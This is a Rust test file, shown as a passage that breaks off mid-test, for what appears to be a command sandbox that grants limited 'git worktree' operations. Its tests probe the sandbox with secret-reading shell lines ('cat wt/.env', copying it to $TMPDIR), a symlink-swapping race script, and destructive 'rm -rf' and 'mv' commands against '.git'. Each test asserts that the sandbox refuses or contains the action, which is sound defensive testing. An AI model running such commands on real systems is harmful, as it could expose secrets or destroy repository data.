    assert!(r.join("a.txt").exists() && r.join("empty").is_dir() && trees.join("bare").is_dir());
}

#[test]
fn a_remove_reads_no_content_of_a_default_secret_name_on_macos() {
    if !cfg!(target_os = "macos") {
        return; // On Linux such a name in a folder is readable for every call (docs/SANDBOX.md).
    }
    let (_d, r) = two_worktrees();
    let trees = r.join(".git/worktrees");
    let lift = window_ml_host::grant::Lift::Remove {
        folder: r.join("wt"),
        beside: vec![],
        entry: trees.join("wt"),
        others: vec![],
    };
    let got = under_lift(
        &r,
        &lift,
        "content: cat wt/.env
         copied: cp wt/.env $TMPDIR/x
         linked: ln wt/.env $TMPDIR/y && cat $TMPDIR/y
         movedcontent: mv wt/.env $TMPDIR/z && cat $TMPDIR/z
         metadata: ls -l wt/.env",
    );
    assert_eq!(got, ["metadata"]);
}

#[test]
fn what_a_prune_with_the_grant_may_do_is_remove_what_is_in_git_worktrees() {
    let mut h = Host::start();
    let run = offers_grant(&mut h);
    h.close();
    if !run {
        return;
    }
    let (_d, r) = two_worktrees();
    let lift = window_ml_host::grant::Lift::Prune { worktrees: r.join(".git/worktrees") };
    let got = under_lift(
        &r,
        &lift,
        "new: mkdir .git/worktrees/new
         edit: echo x >> .git/worktrees/old/HEAD
         moved: mv .git/worktrees/bare .git/worktrees/bare2
         folder: rm -f wt/a.txt
         topfile: rm -f a.txt
         empty: rmdir empty
         head: rm -f .git/HEAD
         entries: rm -rf .git/worktrees/wt .git/worktrees/old .git/worktrees/bare
         itself: rmdir .git/worktrees",
    );
    assert_eq!(got, ["entries"]);
}

#[test]
fn a_grant_waits_for_no_call_that_holds_git_worktrees_and_is_busy_beside_one_that_does_not() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let sleeper = |h: &mut Host| {
        let f = h.ok("spawn", json!({ "argv": ["sleep", "30"], "cwd": r }));
        h.ok("start", json!({ "id": f["id"] }));
        f["id"].as_str().unwrap().to_string()
    };
    let end = |h: &mut Host, id: String| {
        h.ok("cancel", json!({ "id": id }));
        h.done(&id);
    };
    let busy = format!(
        "another command is still running that could write in .git/worktrees of {}: run this command again when that one \
         has ended",
        r.display()
    );
    let linux = cfg!(target_os = "linux");
    // Each of the three beside a call that started when there was no such directory. On macOS every call holds the name.
    let early = sleeper(&mut h);
    let add = worktree(&mut h, &r, &["add", "wt"]);
    let prune = worktree(&mut h, &r, &["prune"]);
    if linux {
        assert_eq!(add, Err(("Busy".into(), busy.clone())));
        assert_eq!(prune, Err(("Busy".into(), busy.clone())));
        assert!(!r.join("wt").exists() && r.join(".git/worktrees").is_dir());
    } else {
        assert_eq!((&add.unwrap()["code"], &prune.unwrap()["code"]), (&json!(0), &json!(0)));
    }
    // One that started since holds it.
    let late = sleeper(&mut h);
    end(&mut h, early);
    let made = if linux { "wt" } else { "w2" };
    assert_eq!(worktree(&mut h, &r, &["add", made]).unwrap()["code"], 0);
    // Until the directory is removed and made again, by git run outside the sandbox: it holds the one before.
    std::fs::remove_dir_all(r.join(".git/worktrees")).unwrap();
    let again = ["worktree", "add", "-q", "--detach", "w3"];
    assert!(Command::new("git").args(again).current_dir(&r).status().unwrap().success());
    let remove = worktree(&mut h, &r, &["remove", "w3"]);
    if linux {
        assert_eq!(remove, Err(("Busy".into(), busy)));
        assert!(r.join("w3/a.txt").exists());
        end(&mut h, late);
    } else {
        // There a `remove` runs beside no call that may write the root.
        assert_eq!(remove, Err(("Busy".into(), runs_beside(&r))));
        end(&mut h, late);
        assert_eq!(worktree(&mut h, &r, &["remove", "w3"]).unwrap()["code"], 0);
    }
    let left = worktree(&mut h, &r, &["prune"]).unwrap();
    assert_eq!(left["code"], 0, "{left}");
    h.close();
}

/// Every file and directory at and under `p`, by its path, with a file's bytes.
fn tree(p: &Path) -> Vec<(PathBuf, Option<Vec<u8>>)> {
    let mut out = vec![];
    let mut stack = vec![p.to_path_buf()];
    while let Some(p) = stack.pop() {
        if p.is_dir() {
            stack.extend(std::fs::read_dir(&p).unwrap().map(|e| e.unwrap().path()));
        }
        out.push((p.clone(), std::fs::read(&p).ok()));
    }
    out.sort();
    out
}

/// The number that tells a directory from another one in its place.
fn inode(p: &Path) -> u64 {
    use std::os::unix::fs::MetadataExt;
    std::fs::symlink_metadata(p).unwrap().ino()
}

/// `git worktree add` of each name, outside the sandbox.
fn worktrees_of(r: &Path, names: &[&str]) {
    for n in names {
        let add = ["worktree", "add", "-q", n];
        assert!(Command::new("git").args(add).current_dir(r).status().unwrap().success());
    }
}

#[test]
fn a_refused_move_leaves_what_is_held_as_it_was_whatever_else_is_in_the_git_directory() {
    // pin: under today's floor a call may make other names in `.git` and write the other files of a worktree's own
    // directory, so a program that copies what it may not move can leave the copy and delete those files
    // (docs/PROTOCOL.md). What is held is asserted: the names in `.git/worktrees`, each still the same directory with its
    // `commondir`, and all of `config` and `hooks`.
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !h.sandbox_available() {
        return h.close();
    }
    let git = r.join(".git");
    worktrees_of(&r, &["wt", "other"]);
    std::fs::create_dir_all(git.join("hooks")).unwrap();
    std::fs::write(git.join("hooks/pre-commit"), "#!/bin/sh\n").unwrap();
    let worktrees = git.join("worktrees");
    let now = || {
        let names = std::fs::read_dir(&worktrees).unwrap().map(|e| e.unwrap().path());
        let mut entries: Vec<_> = names.map(|e| (inode(&e), std::fs::read(e.join("commondir")).ok(), e)).collect();
        entries.sort();
        (inode(&worktrees), entries, tree(&git.join("config")), tree(&git.join("hooks")))
    };
    let (before, other) = (now(), tree(&worktrees.join("other")));
    for (from, to) in [
        ("worktrees/wt", "moved-entry"),
        ("worktrees/wt", "worktrees/renamed"),
        ("worktrees", "moved-worktrees"),
        ("config", "moved-config"),
        ("hooks", "moved-hooks"),
    ] {
        let (_, d) = h.run(json!({ "argv": ["mv", format!(".git/{from}"), format!(".git/{to}")], "cwd": r }));
        assert_ne!(d["code"], 0, "{from} to {to}: {d}");
        assert!(now() == before, "{from} to {to} changed what is held: {d}");
        assert_eq!(d["protectedChanged"], json!([]), "{from} to {to}: {d}");
        // The first two cases name `wt` alone.
        if from == "worktrees/wt" {
            assert!(tree(&worktrees.join("other")) == other, "{from} to {to} reached the other worktree: {d}");
        }
    }
    // The control: another name in `.git` moves.
    let (_, d) = h.run(json!({ "argv": ["mv", ".git/description", ".git/other"], "cwd": r }));
    assert_eq!(d["code"], 0, "{d}");
    h.close();
}

#[test]
fn a_call_may_copy_a_worktrees_own_directory_and_delete_its_files_but_for_what_is_held_there() {
    // pin: what the row above allows for, with no `mv` in it, for a worktree in the root and for one outside every root.
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !h.sandbox_available() {
        return h.close();
    }
    let (_o, outside) = root();
    worktrees_of(&r, &["wt", outside.join("far").to_str().unwrap()]);
    for name in ["wt", "far"] {
        let entry = r.join(".git/worktrees").join(name);
        let (was, commondir) = (inode(&entry), std::fs::read(entry.join("commondir")).unwrap());
        assert!(entry.join("HEAD").exists());
        let script = format!("cp -R .git/worktrees/{name} .git/copy-{name}; rm -rf .git/worktrees/{name}/*");
        let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
        assert_eq!(d["code"], 1, "{name}: `rm` could not remove `commondir`: {d}");
        assert!(r.join(format!(".git/copy-{name}/HEAD")).exists(), "{name}: the copy is there");
        assert_eq!(inode(&entry), was, "{name}: the same directory");
        let left: Vec<_> = std::fs::read_dir(&entry).unwrap().map(|e| e.unwrap().file_name()).collect();
        assert_eq!(left, ["commondir"], "{name}");
        assert_eq!(std::fs::read(entry.join("commondir")).unwrap(), commondir, "{name}");
    }
    assert!(outside.join("far/a.txt").exists(), "its working files are outside the call's roots");
    h.close();
}

#[test]
fn an_add_and_a_remove_with_the_grant_leave_another_worktrees_entry_as_it_was() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    worktrees_of(&r, &["other"]);
    let other = r.join(".git/worktrees/other");
    let before = (inode(&other), tree(&other), tree(&r.join("other")));
    for args in [&["add", "wt"][..], &["remove", "wt"]] {
        let d = worktree(&mut h, &r, args).unwrap();
        assert_eq!(d["code"], 0, "{args:?}: {d}: {}", text(&h.read_all(&d["stderr"])));
        assert_eq!(r.join(".git/worktrees/wt").exists(), args[0] == "add");
        assert!((inode(&other), tree(&other), tree(&r.join("other"))) == before, "{args:?}: {d}");
    }
    h.close();
}

#[test]
fn a_call_whose_root_lies_above_the_repository_makes_a_grant_busy_on_linux() {
    let (_d, r) = root();
    let repo = r.join("repo");
    std::fs::create_dir(&repo).unwrap();
    committed(&repo, &[("a.txt", "a\n")]);
    std::fs::create_dir(repo.join(".git/worktrees")).unwrap();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let (mut above, mut h) = (Host::start_in(&dir, &[]), Host::start_in(&dir, &[]));
    above.ok("configure", json!({ "roots": [r] }));
    h.ok("configure", json!({ "roots": [repo] }));
    if offers_grant(&mut h) {
        let f = above.ok("spawn", json!({ "argv": ["sleep", "30"], "cwd": r }));
        above.ok("start", json!({ "id": f["id"] }));
        let got = worktree(&mut h, &repo, &["add", "wt"]);
        match cfg!(target_os = "linux") {
            true => assert_eq!(got.unwrap_err().0, "Busy"),
            false => assert_eq!(got.unwrap()["code"], 0),
        }
        above.ok("cancel", json!({ "id": f["id"] }));
        above.done(f["id"].as_str().unwrap());
        assert_eq!(worktree(&mut h, &repo, &["add", "w2"]).unwrap()["code"], 0);
    }
    above.close();
    h.close();
}

#[test]
fn the_folder_is_made_in_the_directory_that_was_checked() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    // With `.git/worktrees` there, the call below holds it, and no grant is Busy beside it.
    std::fs::create_dir(r.join(".git/worktrees")).unwrap();
    std::fs::create_dir(r.join("sub")).unwrap();
    let (_o, other) = root();
    // Every second name exists there already, empty.
    let names: Vec<String> = (0..40).map(|i| format!("w{i}")).collect();
    let there: Vec<&String> = names.iter().step_by(2).collect();
    there.iter().for_each(|n| std::fs::create_dir(other.join(n)).unwrap());
    let script = r#"my ($to, $n) = @ARGV; open(my $f, ">", "started"); close $f;
        until (-e "stop") { rename("sub", "real"); symlink($to, "sub"); unlink("sub"); rename("real", "sub"); $n++ }
        print "$n\n";"#;
    let f = h.ok("spawn", json!({ "argv": ["perl", "-e", script, other.to_str().unwrap(), "0"], "cwd": r }));
    let id = f["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id }));
    assert!(appears(&r.join("started"), 5000));
    for n in &names {
        match worktree(
            &mut h,
            &r,
            &["add", "--no-track", "-b", &format!("b-{n}"), r.join("sub").join(n).to_str().unwrap()],
        ) {
            Err((code, why)) => assert_eq!(code, "GrantRefused", "{n}: {why}"),
            Ok(d) => assert!(d["grant"]["kind"] == "git-worktree", "{n}: {d}"),
        }
    }
    std::fs::write(r.join("stop"), "").unwrap();
    let d = h.done(&id);
    let swaps: u64 = text(&h.read_all(&d["stdout"])).trim().parse().unwrap();
    assert!(swaps > 100, "it was replaced all along: {swaps}");
    let left = tree(&other);
    assert_eq!(left.len(), there.len() + 1, "nothing was made outside the root: {left:?}");
    // The control: with the directory at rest the same command works.
    assert_eq!(worktree(&mut h, &r, &["add", "sub/last"]).unwrap()["code"], 0);
    h.close();
}

#[test]
fn a_hook_is_not_looked_for_in_the_repository_during_an_add_with_the_grant() {
    use std::os::unix::fs::PermissionsExt;
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    // The person's own configuration has git say which value of the setting it was given.
    // In the build's own temp directory: the sandbox has a /tmp of its own on Linux.
    let home = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    let told = "[trace2]\n\tnormalTarget = 2\n\tconfigParams = core.hookspath\n";
    std::fs::write(home.path().join(".gitconfig"), told).unwrap();
    let mut h = Host::start_with_env(&[("HOME", home.path().to_str().unwrap())]);
    h.ok("configure", json!({ "roots": [r] }));
    if !offers_grant(&mut h) {
        return h.close();
    }
    let hook = r.join(".git/hooks/post-checkout");
    std::fs::create_dir_all(hook.parent().unwrap()).unwrap();
    std::fs::write(&hook, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    let d = worktree(&mut h, &r, &["add", "wt"]).unwrap();
    let said = text(&h.read_all(&d["stderr"]));
    assert_eq!(d["code"], 0, "{d}: {said}");
    assert!(!said.contains("post-checkout"), "{said}");
    // guards: a grant that starts git without `core.hooksPath`: git then names no value at all.
    let given: Vec<&str> = said.lines().filter_map(|l| l.split_once("core.hookspath=")).map(|(_, v)| v).collect();
    assert!(!given.is_empty() && given.iter().all(|v| v.ends_with("/no-hooks")), "{given:?}: {said}");
    h.close();
}

/// `pid` and each process below it, with its state's letter. Linux only: elsewhere none.
fn call_tree(pid: i32) -> Vec<(i32, String)> {
    // `<pid> (<name>) <state> <parent> …`: the name may hold anything, so the fields are read after its last `)`.
    let stat = |p: i32| {
        let stat = std::fs::read_to_string(format!("/proc/{p}/stat")).ok()?;
        let mut fields = stat.rsplit_once(')')?.1.split_whitespace();
        Some((fields.next()?.to_string(), fields.next()?.parse::<i32>().ok()?))
    };
    let mut found: Vec<_> = stat(pid).map(|(state, _)| (pid, state)).into_iter().collect();
    let mut above = vec![pid];
    while cfg!(target_os = "linux") && !above.is_empty() {
        let all = std::fs::read_dir("/proc").unwrap().flatten();
        let pids = all.filter_map(|e| e.file_name().to_str()?.parse::<i32>().ok());
        let next = pids.filter_map(|p| stat(p).filter(|(_, up)| above.contains(up)).map(|(state, _)| (p, state)));
        let next: Vec<_> = next.collect();
        above = next.iter().map(|(p, _)| *p).collect();
        found.extend(next);
    }
    found
}

/// Sends `sig` to the process group `pid` leads, by the syscall for [`kill_group`]'s reason, and on Linux to each
/// process of the call: the program bubblewrap starts is in a session of its own. After a STOP there it waits until two
/// looks in a row find the same processes, all stopped: a process may stop late, for a cause that is not known, and one
/// that is not stopped may still start another.
fn signal_group(pid: &Value, sig: rustix::process::Signal) {
    use rustix::process::{Pid, Signal, kill_process, kill_process_group};
    let raw = pid.as_i64().and_then(|p| i32::try_from(p).ok()).unwrap();
    kill_process_group(Pid::from_raw(raw).unwrap(), sig).unwrap();
    let until = std::time::Instant::now() + std::time::Duration::from_secs(10);
    let mut last = None;
    loop {
        // One that has ended takes no signal, and one that is stopped takes no second STOP.
        let mut tree = call_tree(raw);
        tree.retain(|(_, state)| state != "Z" && state != "X");
        for (p, _) in tree.iter().filter(|(_, state)| sig != Signal::STOP || state != "T") {
            let _ = kill_process(Pid::from_raw(*p).unwrap(), sig);
        }
        let stopped = tree.iter().all(|(_, state)| state == "T");
        if sig != Signal::STOP || stopped && last.as_ref() == Some(&tree) {
            return;
        }
        assert!(std::time::Instant::now() < until, "not stopped: {tree:?}");
        last = Some(tree);
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
}

/// A `git worktree` command with the grant, stopped as soon as it runs: its id and its process group.
fn stopped_grant(h: &mut Host, r: &Path, args: &[&str]) -> (String, Value) {
    let argv: Vec<&str> = ["git", "worktree"].iter().chain(args).copied().collect();
    let f = h.ok("spawn", json!({ "argv": argv, "cwd": r }));
    let id = f["id"].as_str().unwrap().to_string();
    let pid = h.ok("start", json!({ "id": id, "grant": { "kind": "git-worktree" } }))["pid"].clone();
    signal_group(&pid, rustix::process::Signal::STOP);
    (id, pid)
}

/// Enough files that a `git worktree` command is still at work when [`stopped_grant`] stops it.
fn many_files(r: &Path) {
    for i in 0..3000 {
        std::fs::write(r.join(format!("f{i}")), "x").unwrap();
    }
    for args in [vec!["add", "-A"], vec!["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "many"]] {
        assert!(Command::new("git").args(args).current_dir(r).status().unwrap().success());
    }
}

const ALONE: &str = "a git worktree remove is running in this folder: try again when it has ended";

fn runs_beside(r: &Path) -> String {
    format!(
        "another command is still running that may write in {}: run this command again when that one has ended",
        r.display()
    )
}

#[test]
fn nothing_that_may_write_the_root_starts_while_a_remove_with_the_grant_runs_on_macos() {
    if !cfg!(target_os = "macos") {
        return; // Linux holds the directories themselves.
    }
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    many_files(&r);
    worktrees_of(&r, &["wt", "w2"]);
    let (_e, elsewhere) = root();
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    // The host that runs the `remove`, another one on the same root, and one on another root.
    let mut hosts = [Host::start_in(&dir, &[]), Host::start_in(&dir, &[]), Host::start_in(&dir, &[])];
    for (h, on) in hosts.iter_mut().zip([&r, &r, &elsewhere]) {
        h.ok("configure", json!({ "roots": [on] }));
    }
    let [h, peer, far] = &mut hosts;
    if !offers_grant(h) {
        return hosts.into_iter().for_each(|h| h.close());
    }
    let puts: Vec<Value> = [&mut *h, &mut *peer]
        .into_iter()
        .map(|h| h.ok("put", json!({ "path": "new.txt", "cwd": r, "size": 0 }))["id"].clone())
        .collect();
    let (id, pid) = stopped_grant(h, &r, &["remove", "wt"]);
    let busy = |got: Result<Value, (String, String)>, what: &str| {
        assert_eq!(got, Err(("Busy".into(), ALONE.into())), "{what}");
    };
    for (h, put) in [&mut *h, &mut *peer].into_iter().zip(&puts) {
        let mut spawn = |a: &[&str]| h.ok("spawn", json!({ "argv": a, "cwd": r }))["id"].clone();
        let (one, a, b, reader) = (spawn(&["touch", "x"]), spawn(&["echo"]), spawn(&["cat"]), spawn(&["cat", "a.txt"]));
        busy(h.call("start", json!({ "id": one })), "a call");
        busy(h.call("pipe", json!({ "ids": [a, b] })), "a pipe");
        busy(h.call("commit", json!({ "id": put })), "a put");
        busy(worktree(h, &r, &["add", "w3"]), "an add");
        busy(worktree(h, &r, &["prune"]), "a prune");
        assert_eq!(worktree(h, &r, &["remove", "w2"]), Err(("Busy".into(), runs_beside(&r))), "another remove");
        // The controls: a call that may write no root starts.
        h.ok("start", json!({ "id": reader, "envelope": { "write": "none", "exec": "any" } }));
        assert_eq!(h.done(reader.as_str().unwrap())["code"], 0);
    }
    let (_, d) = far.run(json!({ "argv": ["touch", "x"], "cwd": elsewhere }));
    assert_eq!(d["code"], 0, "a call on another root: {d}");
    assert!(r.join("wt/f1").exists() && !r.join("w3").exists() && !r.join("x").exists() && !r.join("new.txt").exists());
    signal_group(&pid, rustix::process::Signal::CONT);
    let d = h.done(&id);
    assert_eq!(d["code"], 0, "{d}");
    assert!(!r.join("wt").exists() && r.join("w2/f1").exists());
    for (h, put) in [h, peer].into_iter().zip(&puts) {
        let (_, d) = h.run(json!({ "argv": ["touch", "x"], "cwd": r }));
        assert_eq!(d["code"], 0, "{d}");
        // A put answered with Busy is kept, and goes in now: the second finds the first's file.
        let put = h.call("commit", json!({ "id": put }));
        assert!(put.is_ok() || put.unwrap_err().0 == "Exists");
    }
    hosts.into_iter().for_each(|h| h.close());
}

#[test]
fn a_file_put_into_a_folder_is_seen_by_its_removal_or_refused_and_never_accepted_and_gone() {
    use rustix::fs::{FlockOperation, Mode, OFlags};
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    many_files(&r);
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let (mut h, mut peer) = (Host::start_in(&dir, &[]), Host::start_in(&dir, &[]));
    h.ok("configure", json!({ "roots": [r] }));
    peer.ok("configure", json!({ "roots": [r] }));
    if !offers_grant(&mut h) {
        peer.close();
        return h.close();
    }
    let lock = |how: FlockOperation| {
        let flags = OFlags::RDWR | OFlags::CREATE | OFlags::CLOEXEC;
        let fd = rustix::fs::open(dir.join("starts.lock"), flags, Mode::from_raw_mode(0o600)).unwrap();
        rustix::fs::flock(&fd, how).unwrap();
        fd
    };
    // An empty put makes no temp file before its commit, so what git sees is the commit's own.
    let put = |h: &mut Host| h.ok("put", json!({ "path": "wt/new.txt", "cwd": r, "size": 0 }))["id"].clone();
    let spawn =
        |h: &mut Host| h.ok("spawn", json!({ "argv": ["git", "worktree", "remove", "wt"], "cwd": r }))["id"].clone();
    let grant = json!({ "kind": "git-worktree" });
    let into = r.join("wt/new.txt");

    // The commit first: while a file call holds the order of starts the removal waits, and git then finds the file.
    worktrees_of(&r, &["wt"]);
    let (file, id) = (put(&mut peer), spawn(&mut h));
    let held = lock(FlockOperation::LockShared);
    h.send(&json!({ "seq": 9001, "call": "start", "args": { "id": id, "grant": grant } }));
    peer.ok("commit", json!({ "id": file }));
    assert!(into.exists(), "the removal began before the file call ended");
    drop(held);
    let d = h.done_after(9001, id.as_str().unwrap());
    assert_eq!((d["ok"].clone(), into.exists()), (json!(false), true), "git takes away no file it does not track: {d}");

    // Both waiting, and let go at once: whichever is first, a file that was accepted is there.
    std::fs::remove_file(&into).unwrap();
    for turn in 0..6 {
        let (file, id) = (put(&mut peer), spawn(&mut h));
        let held = lock(FlockOperation::LockExclusive);
        let start = json!({ "seq": 9100 + turn, "call": "start", "args": { "id": id, "grant": grant } });
        let commit = json!({ "seq": 9200 + turn, "call": "commit", "args": { "id": file } });
        if turn % 2 == 0 {
            h.send(&start);
            peer.send(&commit);
        } else {
            peer.send(&commit);
            h.send(&start);
        }
        drop(held);
        let answer = peer.recv();
        let d = h.done_after(9100 + turn, id.as_str().unwrap());
        if answer.get("error").is_none() {
            assert_eq!((d["ok"].clone(), into.exists()), (json!(false), true), "accepted: {answer} {d}");
            std::fs::remove_file(&into).unwrap();
        } else {
            // Busy while the removal ran, or its folder was gone by then.
            assert_eq!((d["ok"].clone(), r.join("wt").exists()), (json!(true), false), "refused: {answer} {d}");
            worktrees_of(&r, &["wt"]);
            let _ = peer.call("discard", json!({ "id": file }));
        }
    }
    peer.close();
    h.close();
}

#[test]
fn a_spelling_outside_the_grants_one_form_is_refused_with_the_form_and_makes_nothing() {
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let form = "a grant is for `git worktree add [--no-track] [-b <branch>] <path> [<commit>]`, `git worktree prune` and \
                `git worktree remove <path>`, with no other option; with -b, a <commit> needs --no-track";
    let branches = || {
        let out = Command::new("git").args(["branch", "--list", "topic"]).current_dir(&r).output().unwrap();
        text(&out.stdout)
    };
    for args in [&["add", "-btopic", "wt"][..], &["add", "-b", "topic", "wt", "HEAD"]] {
        assert_eq!(worktree(&mut h, &r, args), Err(("GrantRefused".into(), form.into())), "{args:?}");
        assert!(!r.join("wt").exists() && !r.join(".git/worktrees").exists() && branches().is_empty(), "{args:?}");
    }
    // The control: the host's own form of the second.
    let d = worktree(&mut h, &r, &["add", "--no-track", "-b", "topic", "wt", "HEAD"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    assert!(r.join("wt/a.txt").exists() && !branches().is_empty());
    h.close();
}

#[test]
fn a_folder_that_cannot_be_made_is_refused_in_the_systems_words_with_no_path_in_them() {
    use std::os::unix::fs::PermissionsExt;
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let mode = |p: &Path, m: u32| std::fs::set_permissions(p, std::fs::Permissions::from_mode(m)).unwrap();
    let denied = std::io::Error::from_raw_os_error(13);
    let refused = |h: &mut Host, path: &str, why: String| {
        assert_eq!(worktree(h, &r, &["add", path]), Err(("GrantRefused".into(), why)), "{path}");
    };
    mode(&r.join(".git"), 0o555);
    refused(&mut h, "wt", format!("the repository's .git/worktrees cannot be made: {denied}"));
    mode(&r.join(".git"), 0o755);
    std::fs::create_dir(r.join("locked")).unwrap();
    mode(&r.join("locked"), 0o555);
    refused(&mut h, "locked/wt", format!("the folder cannot be made: {denied}"));
    mode(&r.join("locked"), 0o755);
    let long = "n".repeat(256);
    refused(&mut h, &long, "a name in the path is too long".into());
    refused(&mut h, &format!("{long}/wt"), "a name in the path is too long".into());
    refused(&mut h, "none/wt", "the directory the path is in does not exist".into());
    refused(&mut h, "a.txt/sub/wt", "the directory the path is in does not exist".into());
    mode(&r.join("locked"), 0o600);
    refused(&mut h, "locked/wt", "the path cannot be looked at".into());
    refused(&mut h, "locked/sub/wt", "the path cannot be looked at".into());
    mode(&r.join("locked"), 0o755);
    assert!(!r.join("wt").exists() && std::fs::read_dir(r.join("locked")).unwrap().next().is_none());
    // The longest name a file system here takes is not refused for its length. (With `HEAD` git makes no branch of it.)
    let longest = &long[..255];
    let d = worktree(&mut h, &r, &["add", longest, "HEAD"]).unwrap();
    assert_eq!(d["code"], 0, "{d}");
    assert!(r.join(longest).join("a.txt").exists());
    h.close();
}

#[test]
fn a_command_already_running_may_write_in_a_folder_that_is_removed_and_the_report_is_what_is_there() {
    // pin: on Linux a call started before a `remove` runs on beside it. git says how the removal ended; `done.grant` says
    // what is there; nothing beside the folder goes.
    if !cfg!(target_os = "linux") {
        return; // macOS runs the `remove` alone.
    }
    let (_d, r, mut h) = grant_repo(&[("a.txt", "a\n")]);
    many_files(&r);
    worktrees_of(&r, &["wt", "w2"]);
    if !offers_grant(&mut h) {
        return h.close();
    }
    let writes =
        "touch began; i=0; while [ -d wt ] && [ $i -lt 20000 ]; do i=$((i+1)); : > wt/w$i; done 2>/dev/null; echo end";
    let writer = h.begin(&["sh", "-c", writes], &r);
    let t0 = std::time::Instant::now();
    while !r.join("began").exists() {
        assert!(t0.elapsed().as_secs() < 20, "the writer never ran");
        std::thread::sleep(Duration::from_millis(10));
    }
    let d = worktree(&mut h, &r, &["remove", "wt"]).unwrap();
    let there = r.join("wt").exists();
    assert_eq!(d["grant"]["folder"].is_null(), !there, "{d}");
    assert!(d["ok"] == json!(false) || !there, "git's own answer: {d}");
    assert!(r.join("w2/f1").exists() && r.join("f1").exists() && r.join(".git/worktrees/w2").exists());
    h.ok("cancel", json!({ "id": writer }));
    h.done(&writer);
    h.close();
}

#[test]
fn a_remove_with_the_grant_is_busy_beside_whatever_may_write_the_root_on_macos() {
    let macos = cfg!(target_os = "macos");
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    many_files(&r);
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let (mut h, mut peer) = (Host::start_in(&dir, &[]), Host::start_in(&dir, &[]));
    h.ok("configure", json!({ "roots": [r] }));
    peer.ok("configure", json!({ "roots": [r] }));
    if !macos || !offers_grant(&mut h) {
        peer.close();
        return h.close();
    }
    worktrees_of(&r, &["wt"]);
    let remove = |h: &mut Host, what: &str| {
        assert_eq!(worktree(h, &r, &["remove", "wt"]), Err(("Busy".into(), runs_beside(&r))), "{what}");
        assert!(r.join("wt/a.txt").exists(), "{what}");
    };
    // A group a session registered says nothing of what it writes.
    let g = own_group("sleep 30 & wait");
    peer.ok("register", json!({ "pgid": g.id(), "owner": { "session": "s" } }));
    remove(&mut h, "a registered group of another host");
    remove(&mut peer, "a registered group of this host");
    kill_group(g);
    // An `add` with the grant writes in the root too.
    let (id, pid) = stopped_grant(&mut peer, &r, &["add", "w2"]);
    remove(&mut h, "an add");
    signal_group(&pid, rustix::process::Signal::CONT);
    assert_eq!(peer.done(&id)["code"], 0);
    // A call of this host, of another one, and one whose host is gone.
    let id = marker_call(&mut h, &r, 30, json!({}));
    remove(&mut h, "a call of this host");
    remove(&mut peer, "a call of another host");
    h.ok("cancel", json!({ "id": id }));
    h.done(&id);
    std::fs::remove_file(r.join("started")).unwrap();
    marker_call(&mut peer, &r, 3, json!({ "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 }));
    peer.close();
    remove(&mut h, "an orphan");
    assert!(appears(&r.join("late"), 10_000));
    // The orphan makes its last file just before it ends.
    let end = std::time::Instant::now() + Duration::from_secs(10);
    let last = loop {
        match worktree(&mut h, &r, &["remove", "wt"]) {
            Err((c, _)) if c == "Busy" && std::time::Instant::now() < end => {
                std::thread::sleep(Duration::from_millis(20))
            }
            got => break got.unwrap(),
        }
    };
    assert_eq!(last["code"], 0, "{last}");
    h.close();
}

/// A folder with a `git` that runs the real one, but for a `worktree remove`, which runs the shell's `first` before it.
fn git_whose_remove_runs(first: &str) -> tempfile::TempDir {
    let d = tempfile::tempdir().unwrap();
    let (git, script) = (real_git_dir().join("git"), d.path().join("git"));
    // `exec: "program-only"` holds for it: the shell's own words, then the git of the exec path it answers with.
    let text =
        format!("#!/bin/sh\nif [ \"$1 $2\" = 'worktree remove' ]; then {first}; fi\nexec '{}' \"$@\"\n", git.display());
    std::fs::write(&script, text).unwrap();
    std::fs::set_permissions(&script, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    d
}

#[test]
fn a_remove_that_leaves_its_folder_is_not_ok_whatever_git_ends_with() {
    let (_d, r) = root();
    committed(&r, &[("a.txt", "a\n")]);
    std::fs::create_dir(r.join("sub")).unwrap();
    worktrees_of(&r, &["sub/wt", "sub/w2"]);
    let gone = format!("echo waits; while [ -e '{}' ]; do :; done", r.join("sub").display());
    let bin = git_whose_remove_runs(&gone);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "path": [bin.path().canonicalize().unwrap(), "/usr/bin", "/bin"] }));
    if !offers_grant(&mut h) {
        return h.close();
    }
    let f = h.ok("spawn", json!({ "argv": ["git", "worktree", "remove", "sub/wt"], "cwd": r }));
    let id = f["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id, "grant": { "kind": "git-worktree" } }));
    h.peek_until(&id, json!({}), "stdout", "waits\n".len() as u64);
    // From here the folder is away, so git takes the worktree for one deleted by hand: it drops the entry, with exit 0.
    std::fs::rename(r.join("sub"), r.join("aside")).unwrap();
    let d = h.done(&id);
    std::fs::rename(r.join("aside"), r.join("sub")).unwrap();
